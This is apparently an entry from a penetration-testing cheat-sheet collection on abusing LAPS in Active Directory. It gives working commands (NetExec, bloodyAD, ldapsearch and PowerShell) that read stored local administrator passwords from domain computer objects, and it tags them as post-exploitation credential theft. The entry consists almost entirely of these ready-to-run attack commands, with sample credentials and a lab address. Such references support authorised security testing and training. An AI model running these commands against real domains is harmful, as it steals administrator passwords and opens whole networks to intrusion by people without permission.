---
description: |
  LAPS (Local Administrator Password Solution) abuse — read local administrator passwords stored in Active Directory if permissions allow.
commands:
  - have: Credentials
    cmd: |
      nxc ldap 10.10.10.27 -u sec_user -p 'P@ssw0rd' -M laps

      # bloodyAD — read ALL LAPS passwords you have rights to (legacy ms-Mcs-AdmPwd + Windows LAPS 2023+)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 msldap laps

      # bloodyAD — read single computer (ms-Mcs-AdmPwd = legacy, msLAPS-Password = Windows LAPS 2023+)
      bloodyAD -d senshu.local -u sec_user -p 'P@ssw0rd' --host 10.10.10.27 get object 'TARGET$' --attr ms-Mcs-AdmPwd,msLAPS-Password

      ldapsearch -x -H ldap://10.10.10.27 -D "sec_user@senshu.local" -w 'P@ssw0rd' -b "DC=senshu,DC=local" "(ms-Mcs-AdmPwd=*)" ms-Mcs-AdmPwd
  - have: Shell
    cmd: |
      Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Where-Object {$_.'ms-Mcs-AdmPwd' -ne $null} | Select-Object Name, ms-Mcs-AdmPwd
phase:
  - Post-Exploitation
target_os:
  - Windows
services:
  - Active_Directory
  - LDAP
techniques:
  - Credential_Theft
references:
  - https://github.com/CravateRouge/bloodyAD
  - https://seriotonctf.github.io/BloodyAD-Cheatsheet/
  - https://www.netexec.wiki/
  - https://github.com/p0dalirius/pyLAPS
  - https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/laps.html
---
